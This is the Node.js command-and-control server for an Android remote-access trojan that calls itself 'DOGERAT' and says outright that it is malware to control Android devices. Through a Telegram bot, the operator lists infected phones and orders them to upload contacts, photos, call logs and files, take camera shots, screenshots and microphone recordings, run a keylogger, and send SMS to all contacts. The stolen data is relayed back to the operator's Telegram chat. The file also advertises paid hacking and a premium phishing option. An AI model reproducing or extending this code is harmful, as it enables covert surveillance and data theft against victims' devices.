const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const TelegramBot = require('node-telegram-bot-api');
const https = require('https');
const multer = require('multer');
const fs = require('fs');

// Load configuration
const config = JSON.parse(fs.readFileSync('./data.json', 'utf8'));

// Initialize Express app
const app = express();
const server = http.createServer(app);
const io = new Server(server);
const upload = multer();
const bot = new TelegramBot(config.token, { polling: true, request: {} });

// Store session data
const sessionData = new Map();

// Available actions
const actions = [
    '✯ Contacts ✯', '✯ Gallery ✯', '✯ Calls ✯',
    '✯ Apps ✯', '✯ Main camera ✯', '✯ Selfie Camera ✯',
    '✯ Screenshot ✯', '✯ Microphone ✯', '✯ Encrypt ✯',
    '✯ Decrypt ✯', '✯ Keylogger ON ✯', '✯ Keylogger OFF ✯',
    '✯ File explorer ✯', '✯ Phishing ✯', '✯ Play audio ✯',
    '✯ Stop Audio ✯', '✯ Toast ✯', '✯ Vibrate ✯',
    '✯ Open URL ✯', '✯ Send SMS ✯', '✯ Send SMS to all contacts ✯',
    '✯ Pop notification ✯', '✯ Clipboard ✯', '✯ About us ✯',
    '✯ Back to main menu ✯'
];

// File upload endpoint
app.post('/upload', upload.single('file'), (req, res) => {
    const fileName = req.file.originalname;
    const deviceId = req.body.deviceId;
    
    bot.sendDocument(config.id, req.file.buffer, {
        caption: `<b>✯ File received from → ${deviceId}</b>`,
        parse_mode: 'HTML'
    }, {
        filename: fileName,
        contentType: req.file.mimetype
    });
    
    res.send('Done');
});

// Health check endpoint
app.get('/text', (req, res) => {
    res.send(config.id);
});

// Socket.io connection handling
io.on('connection', (socket) => {
    const handshake = socket.handshake;
    const headers = handshake.headers;
    
    const deviceId = headers.deviceid || 'unknown';
    const deviceName = `${deviceId}-${io.sockets.sockets.size}`;
    const model = headers.model || 'no information';
    const ip = headers.ip || 'no information';
    const time = headers.time || new Date().toISOString();
    
    // Store device info in socket
    socket.deviceId = deviceName;
    socket.model = model;
    socket.ip = ip;
    
    // Send notification to Telegram
    const welcomeMessage = `
<b>✯ New device connected</b>

<b>Device</b> → ${deviceName}
<b>model</b> → ${model}
<b>ip</b> → ${ip}
<b>time</b> → ${time}

`;
    
    bot.sendMessage(config.id, welcomeMessage, { parse_mode: 'HTML' });
    
    // Handle disconnection
    socket.on('disconnect', () => {
        const disconnectMessage = `
<b>✯ Device disconnected</b>

<b>Device</b> → ${deviceName}
<b>model</b> → ${model}
<b>ip</b> → ${ip}
<b>time</b> → ${new Date().toISOString()}

`;
        
        bot.sendMessage(config.id, disconnectMessage, { parse_mode: 'HTML' });
    });
    
    // Handle messages from device
    socket.on('message', (message) => {
        const receivedMessage = `
<b>✯ Message received from → ${deviceName}</b>

<b>Message</b> → ${message}
`;
        
        bot.sendMessage(config.id, receivedMessage, { parse_mode: 'HTML' });
    });
    
    // Handle command responses from device
    socket.on('commend', (data) => {
        if (data.response) {
            bot.sendMessage(config.id, data.response, { parse_mode: 'HTML' });
        }
    });
});

// Telegram bot command handler
bot.on('message', (msg) => {
    const chatId = config.id;
    const text = msg.text;
    
    // Start command
    if (text === '/start') {
        const welcomeText = `
<b>✯ Welcome to DOGERAT</b>

DOGERAT is a malware to control Android devices
Any misuse is the responsibility of the person!

`;
        
        bot.sendMessage(chatId, welcomeText, {
            parse_mode: 'HTML',
            reply_markup: {
                keyboard: [
                    ['✯ Devices ✯', '✯ All ✯'],
                    ['✯ About us ✯']
                ],
                resize_keyboard: true
            }
        });
        return;
    }
    
    // Handle different action states
    const currentAction = sessionData.get('currentAction');
    const currentTarget = sessionData.get('currentTarget');
    
    // Text action
    if (currentAction === 'text') {
        handleTextAction(text, currentTarget, chatId);
        return;
    }
    
    // Notification action
    if (currentAction === 'notification') {
        handleNotificationAction(text, currentTarget, chatId);
        return;
    }
    
    // SMS text input
    if (currentAction === 'smsText') {
        handleSmsTextAction(text, chatId);
        return;
    }
    
    // SMS number input
    if (currentAction === 'smsNumber') {
        handleSmsNumberAction(text, currentTarget, chatId);
        return;
    }
    
    // Toast text action
    if (currentAction === 'toastText') {
        handleToastAction(text, currentTarget, chatId);
        return;
    }
    
    // Pop notification action
    if (currentAction === 'popNotification') {
        handlePopNotificationAction(text, currentTarget, chatId);
        return;
    }
    
    // Microphone duration
    if (currentAction === 'microphoneDuration') {
        handleMicrophoneAction(text, currentTarget, chatId);
        return;
    }
    
    // Encrypt action
    if (currentAction === 'encrypt') {
        handleEncryptAction(text, currentTarget, chatId);
        return;
    }
    
    // Decrypt action
    if (currentAction === 'decrypt') {
        handleDecryptAction(text, currentTarget, chatId);
        return;
    }
    
    // Play audio URL
    if (currentAction === 'playAudio') {
        handlePlayAudioAction(text, currentTarget, chatId);
        return;
    }
    
    // Stop audio
    if (currentAction === 'stopAudio') {
        handleStopAudioAction(currentTarget, chatId);
        return;
    }
    
    // Vibrate duration
    if (currentAction === 'vibrate') {
        handleVibrateAction(text, currentTarget, chatId);
        return;
    }
    
    // Open URL
    if (currentAction === 'openUrl') {
        handleOpenUrlAction(text, currentTarget, chatId);
        return;
    }
    
    // SMS to all contacts
    if (currentAction === 'smsToAllContacts') {
        handleSmsToAllContactsAction(text, currentTarget, chatId);
        return;
    }
    
    // List devices
    if (text === '✯ Devices ✯') {
        listDevices(chatId);
        return;
    }
    
    // List all devices for selection
    if (text === '✯ All ✯') {
        listAllDevicesForSelection(chatId);
        return;
    }
    
    // About us
    if (text === '✯ About us ✯') {
        showAboutUs(chatId);
        return;
    }
    
    // Cancel action
    if (text === '✯ Cancel action ✯') {
        cancelAction(chatId);
        return;
    }
    
    // Back to main menu
    if (text === '✯ Back to main menu ✯') {
        bot.sendMessage(chatId, '<b>✯ Welcome to DOGERAT</b>\n\n', { parse_mode: 'HTML' });
        return;
    }
    
    // Check if it's an action button
    if (actions.includes(text)) {
        handleActionButton(text, chatId);
        return;
    }
    
    // Check if it's a device selection
    handleDeviceSelection(text, chatId);
});

// Action handler functions
function handleTextAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'text',
            extras: [{ key: 'message', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'text',
            extras: [{ key: 'message', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handleNotificationAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'notification',
            extras: [{ key: 'text', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'notification',
            extras: [{ key: 'text', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handleSmsTextAction(text, chatId) {
    sessionData.set('smsText', text);
    sessionData.set('currentAction', 'smsNumber');
    
    bot.sendMessage(chatId, `<b>✯ Now Enter a message that you want to send to ${text}</b>\n\n`, {
        parse_mode: 'HTML',
        reply_markup: {
            keyboard: [['✯ Cancel action ✯']],
            resize_keyboard: true,
            one_time_keyboard: true
        }
    });
}

function handleSmsNumberAction(text, target, chatId) {
    const smsText = sessionData.get('smsText');
    
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'sendSms',
            extras: [
                { key: 'number', value: text },
                { key: 'text', value: smsText }
            ]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'sendSms',
            extras: [
                { key: 'number', value: text },
                { key: 'text', value: smsText }
            ]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    sessionData.delete('smsText');
    
    sendSuccessMessage(chatId);
}

function handleToastAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'toast',
            extras: [{ key: 'text', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'toast',
            extras: [{ key: 'text', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handlePopNotificationAction(text, target, chatId) {
    sessionData.set('notificationText', text);
    
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'popNotification',
            extras: [{ key: 'text', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'popNotification',
            extras: [
                { key: 'text', value: text },
                { key: 'url', value: sessionData.get('url') || '' }
            ]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    sessionData.delete('url');
    
    sendSuccessMessage(chatId);
}

function handleMicrophoneAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'microphone',
            extras: [{ key: 'duration', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'microphone',
            extras: [{ key: 'duration', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handleEncryptAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'encrypt',
            extras: [{ key: 'text', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'encrypt',
            extras: [{ key: 'text', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handleDecryptAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'decrypt',
            extras: [{ key: 'text', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'decrypt',
            extras: [{ key: 'text', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handlePlayAudioAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'playAudio',
            extras: [{ key: 'url', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'playAudio',
            extras: [{ key: 'url', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handleStopAudioAction(target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'stopAudio',
            extras: []
        });
    } else {
        io.to(target).emit('commend', {
            request: 'stopAudio',
            extras: []
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handleVibrateAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'vibrate',
            extras: [{ key: 'duration', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'vibrate',
            extras: [{ key: 'duration', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handleOpenUrlAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'openUrl',
            extras: [{ key: 'url', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'openUrl',
            extras: [{ key: 'url', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function handleSmsToAllContactsAction(text, target, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: 'smsToAllContacts',
            extras: [{ key: 'text', value: text }]
        });
    } else {
        io.to(target).emit('commend', {
            request: 'smsToAllContacts',
            extras: [{ key: 'text', value: text }]
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
    
    sendSuccessMessage(chatId);
}

function listDevices(chatId) {
    const sockets = io.sockets.sockets;
    
    if (sockets.size === 0) {
        bot.sendMessage(chatId, '<b>✯ There is no connected device</b>\n\n', { parse_mode: 'HTML' });
        return;
    }
    
    let deviceList = `<b>✯ Connected devices count : ${sockets.size}</b>\n\n`;
    let count = 1;
    
    sockets.forEach((socket, id) => {
        deviceList += `<b>Device ${count}</b>\n`;
        deviceList += `<b>Device</b> → ${socket.deviceId || 'Unknown'}\n`;
        deviceList += `<b>model</b> → ${socket.model || 'Unknown'}\n`;
        deviceList += `<b>ip</b> → ${socket.ip || 'Unknown'}\n`;
        deviceList += `<b>time</b> → ${socket.handshake.headers.time || 'Unknown'}\n\n`;
        count++;
    });
    
    bot.sendMessage(chatId, deviceList, { parse_mode: 'HTML' });
}

function listAllDevicesForSelection(chatId) {
    const sockets = io.sockets.sockets;
    
    if (sockets.size === 0) {
        bot.sendMessage(chatId, '<b>✯ There is no connected device</b>\n\n', { parse_mode: 'HTML' });
        return;
    }
    
    const keyboard = [];
    
    sockets.forEach((socket, id) => {
        keyboard.push([socket.deviceId || 'Unknown Device']);
    });
    
    keyboard.push(['All devices']);
    keyboard.push(['✯ Back to main menu ✯']);
    
    bot.sendMessage(chatId, '<b>✯ Select device to perform action</b>\n\n', {
        parse_mode: 'HTML',
        reply_markup: {
            keyboard: keyboard,
            resize_keyboard: true,
            one_time_keyboard: true
        }
    });
}

function showAboutUs(chatId) {
    const aboutText = `
<b>✯ If you want to hire us for any paid work please contact @sphanter
We hack, We leak, We make malware

Telegram → @CUBERSHIELDX
ADMIN → @SPHANTER</b>

`;
    
    bot.sendMessage(chatId, aboutText, { parse_mode: 'HTML' });
}

function cancelAction(chatId) {
    const target = sessionData.get('currentTarget');
    
    if (target === 'all') {
        bot.sendMessage(chatId, '<b>✯ Select action to perform for all available devices</b>\n\n', {
            parse_mode: 'HTML',
            reply_markup: {
                keyboard: [
                    ['✯ Contacts ✯', '✯ Gallery ✯'],
                    ['✯ Calls ✯', '✯ Apps ✯'],
                    ['✯ Main camera ✯', '✯ Selfie Camera ✯'],
                    ['✯ Screenshot ✯', '✯ Microphone ✯'],
                    ['✯ Encrypt ✯', '✯ Decrypt ✯'],
                    ['✯ Keylogger ON ✯', '✯ Keylogger OFF ✯'],
                    ['✯ File explorer ✯', '✯ Phishing ✯'],
                    ['✯ Play audio ✯', '✯ Stop Audio ✯'],
                    ['✯ Toast ✯', '✯ Vibrate ✯'],
                    ['✯ Open URL ✯', '✯ Send SMS ✯'],
                    ['✯ Pop notification ✯'],
                    ['✯ Clipboard ✯'],
                    ['✯ Back to main menu ✯']
                ],
                resize_keyboard: true,
                one_time_keyboard: true
            }
        });
    } else {
        let deviceName = 'Unknown';
        const socket = io.sockets.sockets.get(target);
        if (socket) {
            deviceName = socket.deviceId || 'Unknown';
        }
        
        bot.sendMessage(chatId, `<b>✯ Select action to perform for ${deviceName}</b>\n\n`, {
            parse_mode: 'HTML',
            reply_markup: {
                keyboard: [
                    ['✯ Contacts ✯', '✯ Gallery ✯'],
                    ['✯ Calls ✯', '✯ Apps ✯'],
                    ['✯ Main camera ✯', '✯ Selfie Camera ✯'],
                    ['✯ Screenshot ✯', '✯ Microphone ✯'],
                    ['✯ Encrypt ✯', '✯ Decrypt ✯'],
                    ['✯ Keylogger ON ✯', '✯ Keylogger OFF ✯'],
                    ['✯ File explorer ✯', '✯ Phishing ✯'],
                    ['✯ Play audio ✯', '✯ Stop Audio ✯'],
                    ['✯ Toast ✯', '✯ Vibrate ✯'],
                    ['✯ Open URL ✯', '✯ Send SMS ✯'],
                    ['✯ Pop notification ✯'],
                    ['✯ Clipboard ✯'],
                    ['✯ Back to main menu ✯']
                ],
                resize_keyboard: true,
                one_time_keyboard: true
            }
        });
    }
    
    sessionData.delete('currentTarget');
    sessionData.delete('currentAction');
}

function handleActionButton(action, chatId) {
    const target = sessionData.get('currentTarget');
    
    switch (action) {
        case '✯ Contacts ✯':
            executeCommand(target, 'contacts', chatId);
            break;
            
        case '✯ Gallery ✯':
            executeCommand(target, 'gallery', chatId);
            break;
            
        case '✯ Calls ✯':
            executeCommand(target, 'calls', chatId);
            break;
            
        case '✯ Apps ✯':
            executeCommand(target, 'apps', chatId);
            break;
            
        case '✯ Main camera ✯':
            executeCommand(target, 'main-camera', chatId);
            break;
            
        case '✯ Selfie Camera ✯':
            executeCommand(target, 'selfie-camera', chatId);
            break;
            
        case '✯ Screenshot ✯':
            executeCommand(target, 'screenshot', chatId);
            break;
            
        case '✯ Microphone ✯':
            sessionData.set('currentAction', 'microphoneDuration');
            bot.sendMessage(chatId, '<b>✯ Enter the microphone recording duration in seconds</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Encrypt ✯':
            sessionData.set('currentAction', 'encrypt');
            bot.sendMessage(chatId, '<b>✯ Enter text that you want to encrypt</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Decrypt ✯':
            sessionData.set('currentAction', 'decrypt');
            bot.sendMessage(chatId, '<b>✯ Enter text that you want to decrypt</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Keylogger ON ✯':
            executeCommand(target, 'keylogger-on', chatId);
            break;
            
        case '✯ Keylogger OFF ✯':
            executeCommand(target, 'keylogger-off', chatId);
            break;
            
        case '✯ File explorer ✯':
            bot.sendMessage(chatId, '<b>✯ This option is only available on premium version dm to buy @sphanter</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['✯ Devices ✯', '✯ All ✯'],
                        ['✯ About us ✯']
                    ],
                    resize_keyboard: true
                }
            });
            break;
            
        case '✯ Phishing ✯':
            bot.sendMessage(chatId, '<b>✯ This option is only available on premium version dm to buy @sphanter</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['✯ Devices ✯', '✯ All ✯'],
                        ['✯ About us ✯']
                    ],
                    resize_keyboard: true
                }
            });
            break;
            
        case '✯ Play audio ✯':
            sessionData.set('currentAction', 'playAudio');
            bot.sendMessage(chatId, '<b>✯ Enter audio file URL</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Stop Audio ✯':
            sessionData.set('currentAction', 'stopAudio');
            bot.sendMessage(chatId, '<b>✯ This option will stop any playing audio</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Toast ✯':
            sessionData.set('currentAction', 'toastText');
            bot.sendMessage(chatId, '<b>✯ Enter a message that you want to appear in toast box</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Vibrate ✯':
            sessionData.set('currentAction', 'vibrate');
            bot.sendMessage(chatId, '<b>✯ Enter the duration you want the device to vibrate in seconds</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Open URL ✯':
            sessionData.set('currentAction', 'openUrl');
            bot.sendMessage(chatId, '<b>✯ Enter URL to open</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Send SMS ✯':
            sessionData.set('currentAction', 'smsText');
            bot.sendMessage(chatId, '<b>✯ Enter a phone number that you want to send SMS</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Send SMS to all contacts ✯':
            sessionData.set('currentAction', 'smsToAllContacts');
            bot.sendMessage(chatId, '<b>✯ Enter text that you want to send to all target contacts</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [['✯ Cancel action ✯']],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
            break;
            
        case '✯ Pop notification ✯':
            bot.sendMessage(chatId, '<b>✯ This option is only available on premium version dm to buy @sphanter</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['✯ Devices ✯', '✯ All ✯'],
                        ['✯ About us ✯']
                    ],
                    resize_keyboard: true
                }
            });
            break;
            
        case '✯ Clipboard ✯':
            bot.sendMessage(chatId, '<b>✯ This option is only available on premium version dm to buy @sphanter</b>\n\n', {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['✯ Devices ✯', '✯ All ✯'],
                        ['✯ About us ✯']
                    ],
                    resize_keyboard: true
                }
            });
            break;
            
        case '✯ Back to main menu ✯':
            bot.sendMessage(chatId, '<b>✯ Welcome to DOGERAT</b>\n\n', { parse_mode: 'HTML' });
            break;
    }
}

function executeCommand(target, command, chatId) {
    if (target === 'all') {
        io.sockets.emit('commend', {
            request: command,
            extras: []
        });
    } else {
        io.to(target).emit('commend', {
            request: command,
            extras: []
        });
    }
    
    sessionData.delete('currentTarget');
    sendSuccessMessage(chatId);
}

function handleDeviceSelection(text, chatId) {
    // Check if it's a device selection
    const sockets = io.sockets.sockets;
    let found = false;
    
    sockets.forEach((socket, id) => {
        if (text === socket.deviceId) {
            sessionData.set('currentTarget', id);
            found = true;
            
            bot.sendMessage(chatId, `<b>✯ Select action to perform for ${socket.deviceId}</b>\n\n`, {
                parse_mode: 'HTML',
                reply_markup: {
                    keyboard: [
                        ['✯ Contacts ✯', '✯ Gallery ✯'],
                        ['✯ Calls ✯', '✯ Apps ✯'],
                        ['✯ Main camera ✯', '✯ Selfie Camera ✯'],
                        ['✯ Screenshot ✯', '✯ Microphone ✯'],
                        ['✯ Encrypt ✯', '✯ Decrypt ✯'],
                        ['✯ Keylogger ON ✯', '✯ Keylogger OFF ✯'],
                        ['✯ File explorer ✯', '✯ Phishing ✯'],
                        ['✯ Play audio ✯', '✯ Stop Audio ✯'],
                        ['✯ Toast ✯', '✯ Vibrate ✯'],
                        ['✯ Open URL ✯', '✯ Send SMS ✯'],
                        ['✯ Pop notification ✯'],
                        ['✯ Clipboard ✯'],
                        ['✯ Back to main menu ✯']
                    ],
                    resize_keyboard: true,
                    one_time_keyboard: true
                }
            });
        }
    });
    
    // Check if it's "All devices" selection
    if (text === 'All devices') {
        sessionData.set('currentTarget', 'all');
        found = true;
        
        bot.sendMessage(chatId, '<b>✯ Select action to perform for all available devices</b>\n\n', {
            parse_mode: 'HTML',
            reply_markup: {
                keyboard: [
                    ['✯ Contacts ✯', '✯ Gallery ✯'],
                    ['✯ Calls ✯', '✯ Apps ✯'],
                    ['✯ Main camera ✯', '✯ Selfie Camera ✯'],
                    ['✯ Screenshot ✯', '✯ Microphone ✯'],
                    ['✯ Encrypt ✯', '✯ Decrypt ✯'],
                    ['✯ Keylogger ON ✯', '✯ Keylogger OFF ✯'],
                    ['✯ File explorer ✯', '✯ Phishing ✯'],
                    ['✯ Play audio ✯', '✯ Stop Audio ✯'],
                    ['✯ Toast ✯', '✯ Vibrate ✯'],
                    ['✯ Open URL ✯', '✯ Send SMS ✯'],
                    ['✯ Pop notification ✯'],
                    ['✯ Clipboard ✯'],
                    ['✯ Back to main menu ✯']
                ],
                resize_keyboard: true,
                one_time_keyboard: true
            }
        });
    }
    
    return found;
}

function sendSuccessMessage(chatId) {
    bot.sendMessage(chatId, '<b>✯ The request was executed successfully, you will receive device response soon ...\n\n✯ Return to main menu</b>\n\n', {
        parse_mode: 'HTML',
        reply_markup: {
            keyboard: [
                ['✯ Devices ✯', '✯ All ✯'],
                ['✯ About us ✯']
            ],
            resize_keyboard: true
        }
    });
}

// Ping devices every 5 seconds to keep connection alive
setInterval(() => {
    io.sockets.sockets.forEach((socket, id) => {
        io.to(id).emit('ping', {});
    });
}, 5000);

// Keepalive to prevent server sleep (ping external URL every 12 hours)
setInterval(() => {
    https.get(config.url || 'https://google.com', (res) => {
        // Just to keep server awake
    }).on('error', (err) => {
        // Ignore errors
    });
}, 43200000); // 12 hours

// Start server
const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`DOGERAT C2 Server listening on port ${PORT}`);
    console.log(`Telegram Bot: @${config.token ? 'Active' : 'Not Configured'}`);
    console.log(`Admin: @SPHANTER`);
    console.log(`Contact: @CUBERSHIELDX`);
});